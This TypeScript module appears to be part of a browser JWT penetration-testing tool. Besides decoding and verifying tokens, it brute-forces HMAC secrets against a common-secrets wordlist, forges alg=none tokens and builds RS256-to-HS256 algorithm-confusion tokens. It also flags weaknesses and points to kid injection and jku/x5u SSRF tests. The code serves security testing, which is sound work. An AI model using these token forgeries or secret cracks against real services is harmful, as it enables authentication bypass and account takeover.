// Client-side JWT decode, (re-)signing, attack-token crafting and static
// weakness analysis. HMAC signing/verification uses Web Crypto.

import commonSecretsRaw from './jwt-common-secrets.txt?raw'

const enc = new TextEncoder()
const dec = new TextDecoder()

function b64urlToBytes(s: string): Uint8Array {
  let t = s.replace(/-/g, '+').replace(/_/g, '/').replace(/\s+/g, '')
  while (t.length % 4) t += '='
  const bin = atob(t)
  const out = new Uint8Array(bin.length)
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i)
  return out
}
function bytesToB64url(b: Uint8Array): string {
  let s = ''
  for (let i = 0; i < b.length; i++) s += String.fromCharCode(b[i])
  return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
}
const b64urlDecodeStr = (s: string) => dec.decode(b64urlToBytes(s))
const b64urlEncodeStr = (s: string) => bytesToB64url(enc.encode(s))

export interface DecodedJwt {
  header: Record<string, unknown>
  payload: Record<string, unknown>
  headerText: string
  payloadText: string
  signature: string
  alg: string
  error?: string
}

/** Decodes a compact JWS without verifying it. */
export function decodeJwt(token: string): DecodedJwt | { error: string } {
  const raw = token.trim().replace(/^Bearer\s+/i, '')
  const parts = raw.split('.')
  if (parts.length < 2) return { error: 'Not a JWT: expected header.payload.signature' }
  try {
    const header = JSON.parse(b64urlDecodeStr(parts[0]))
    const payload = JSON.parse(b64urlDecodeStr(parts[1]))
    return {
      header, payload,
      headerText: JSON.stringify(header, null, 2),
      payloadText: JSON.stringify(payload, null, 2),
      signature: parts[2] ?? '',
      alg: String(header.alg ?? ''),
    }
  } catch (e) {
    return { error: `Could not decode: ${(e as Error).message}` }
  }
}

const HASH: Record<string, string> = { HS256: 'SHA-256', HS384: 'SHA-384', HS512: 'SHA-512' }

async function hmac(signingInput: string, secret: string, alg: string): Promise<Uint8Array> {
  const hash = HASH[alg.toUpperCase()]
  if (!hash) throw new Error(`unsupported alg ${alg}`)
  const key = await crypto.subtle.importKey('raw', enc.encode(secret), { name: 'HMAC', hash }, false, ['sign'])
  const sig = await crypto.subtle.sign('HMAC', key, enc.encode(signingInput))
  return new Uint8Array(sig)
}

/** Re-signs header+payload (given as JSON text) with an HMAC secret. */
export async function signHS(headerText: string, payloadText: string, alg: string, secret: string): Promise<string> {
  const header = { ...JSON.parse(headerText), alg }
  const h = b64urlEncodeStr(JSON.stringify(header))
  const p = b64urlEncodeStr(JSON.stringify(JSON.parse(payloadText)))
  const sig = await hmac(`${h}.${p}`, secret, alg)
  return `${h}.${p}.${bytesToB64url(sig)}`
}

/** Verifies an HMAC-signed token against a secret. */
export async function verifyHS(token: string, secret: string): Promise<boolean> {
  const parts = token.trim().replace(/^Bearer\s+/i, '').split('.')
  if (parts.length !== 3) return false
  const alg = String(JSON.parse(b64urlDecodeStr(parts[0])).alg ?? '')
  if (!HASH[alg.toUpperCase()]) return false
  const expect = await hmac(`${parts[0]}.${parts[1]}`, secret, alg)
  const got = b64urlToBytes(parts[2])
  if (expect.length !== got.length) return false
  let diff = 0
  for (let i = 0; i < expect.length; i++) diff |= expect[i] ^ got[i]
  return diff === 0
}

/** Splits raw wordlist text into candidate secrets: one per line, blank lines
 *  and #-comments skipped, trailing CR trimmed, duplicates dropped. Secrets are
 *  taken verbatim (no normalisation) so any byte sequence can be a candidate. */
export function parseSecretList(raw: string): string[] {
  const out: string[] = []
  const seen = new Set<string>()
  for (let line of raw.split('\n')) {
    if (line.endsWith('\r')) line = line.slice(0, -1)
    if (line === '' || line.startsWith('#') || seen.has(line)) continue
    seen.add(line)
    out.push(line)
  }
  return out
}

/** Built-in list of common/default JWT HMAC secrets, tried before any imported
 *  wordlist so a weak key is caught without the tester supplying their own. */
export const COMMON_SECRETS = parseSecretList(commonSecretsRaw)

export interface CrackResult {
  cracked: boolean
  secret: string
  tried: number
}

/** Brute-forces an HMAC token's secret by signing its signing-input with each
 *  candidate and comparing to the token's signature — the standard JWT secret
 *  attack. onProgress is called periodically (yielding to the event loop) so the
 *  UI stays responsive, and an AbortSignal can stop a long run. Candidates Web
 *  Crypto cannot use as a key (e.g. the empty string) are skipped. Throws if the
 *  token isn't an HS* JWS. */
export async function crackHS(
  token: string,
  candidates: string[],
  onProgress?: (tried: number, total: number) => void,
  signal?: AbortSignal,
): Promise<CrackResult> {
  const parts = token.trim().replace(/^Bearer\s+/i, '').split('.')
  if (parts.length !== 3) throw new Error('not a well-formed JWT (expected header.payload.signature)')
  const alg = String(JSON.parse(b64urlDecodeStr(parts[0])).alg ?? '')
  const hash = HASH[alg.toUpperCase()]
  if (!hash) throw new Error(`only HS256/HS384/HS512 secrets can be cracked (token alg = ${alg || 'none'})`)
  const signingInput = enc.encode(`${parts[0]}.${parts[1]}`)
  const expected = b64urlToBytes(parts[2])

  const seen = new Set<string>()
  let tried = 0
  for (const secret of candidates) {
    if (seen.has(secret)) continue
    seen.add(secret)
    if (signal?.aborted) break
    let sig: Uint8Array
    try {
      const key = await crypto.subtle.importKey('raw', enc.encode(secret), { name: 'HMAC', hash }, false, ['sign'])
      sig = new Uint8Array(await crypto.subtle.sign('HMAC', key, signingInput))
    } catch {
      continue // Web Crypto rejects this candidate as a key (e.g. empty) — skip it.
    }
    tried++
    if (sig.length === expected.length) {
      let diff = 0
      for (let i = 0; i < sig.length; i++) diff |= sig[i] ^ expected[i]
      if (diff === 0) return { cracked: true, secret, tried }
    }
    if (onProgress && tried % 500 === 0) { onProgress(tried, candidates.length); await new Promise((r) => setTimeout(r)) }
  }
  return { cracked: false, secret: '', tried }
}

/** alg=none attack token: header alg set to "none", empty signature. */
export function craftNone(headerText: string, payloadText: string, variant = 'none'): string {
  const header = { ...JSON.parse(headerText), alg: variant }
  const h = b64urlEncodeStr(JSON.stringify(header))
  const p = b64urlEncodeStr(JSON.stringify(JSON.parse(payloadText)))
  return `${h}.${p}.`
}

/** RS256→HS256 confusion: sign with HMAC using the RSA public key text as the
 *  secret, so a server that accepts HS256 verifies it with its public key. */
export async function craftAlgConfusion(headerText: string, payloadText: string, publicKey: string): Promise<string> {
  return signHS(JSON.stringify({ ...JSON.parse(headerText), alg: 'HS256' }), payloadText, 'HS256', publicKey)
}

export interface Finding {
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info'
  title: string
  detail: string
}

const fmtTime = (v: unknown) => (typeof v === 'number' ? new Date(v * 1000).toISOString().replace('.000', '') : String(v))

/** Static weakness analysis of a decoded token. */
export function analyzeJwt(d: DecodedJwt): Finding[] {
  const out: Finding[] = []
  const alg = d.alg.toUpperCase()
  const now = Math.floor(Date.now() / 1000)

  if (alg === 'NONE' || alg === '') {
    out.push({ severity: 'critical', title: 'alg = none', detail: 'The token declares no signature algorithm. If the server honours this, anyone can forge tokens.' })
  } else if (alg.startsWith('HS')) {
    out.push({ severity: 'medium', title: `Symmetric signature (${alg})`, detail: 'HMAC uses a shared secret. If the secret is weak or leaked, tokens can be forged — try the secret cracker below.' })
  } else if (alg.startsWith('RS') || alg.startsWith('ES') || alg.startsWith('PS')) {
    out.push({ severity: 'info', title: `Asymmetric signature (${alg})`, detail: 'Signed with a private key. Test for algorithm confusion (RS→HS) if the public key is known — craft a token below.' })
  } else {
    out.push({ severity: 'low', title: `Unusual algorithm (${alg})`, detail: 'Verify the server restricts accepted algorithms.' })
  }

  const exp = d.payload.exp
  if (exp === undefined) out.push({ severity: 'medium', title: 'No expiry (exp)', detail: 'The token never expires, so a captured token stays valid indefinitely.' })
  else if (typeof exp === 'number') {
    if (exp < now) out.push({ severity: 'info', title: 'Token expired', detail: `exp ${fmtTime(exp)} is in the past.` })
    else if (exp - (typeof d.payload.iat === 'number' ? (d.payload.iat as number) : now) > 60 * 60 * 24 * 7)
      out.push({ severity: 'low', title: 'Long-lived token', detail: `Valid until ${fmtTime(exp)} — a long window increases replay risk.` })
  }
  if (d.payload.iat === undefined) out.push({ severity: 'low', title: 'No issued-at (iat)', detail: 'Without iat the server cannot reason about token age.' })

  const h = d.header as Record<string, unknown>
  if (h.kid !== undefined) out.push({ severity: 'low', title: 'kid header present', detail: 'Key-ID is used to select the verification key. Test for path traversal / SQL injection in kid.' })
  if (h.jku !== undefined) out.push({ severity: 'high', title: 'jku header present', detail: 'The server may fetch the key from a URL in the token — test for SSRF and key injection.' })
  if (h.x5u !== undefined) out.push({ severity: 'high', title: 'x5u header present', detail: 'Certificate URL in the token — test for SSRF and key injection.' })
  if (h.jwk !== undefined) out.push({ severity: 'high', title: 'Embedded jwk header', detail: 'A key embedded in the token header may be trusted for verification — test key injection.' })

  return out
}

export { fmtTime }
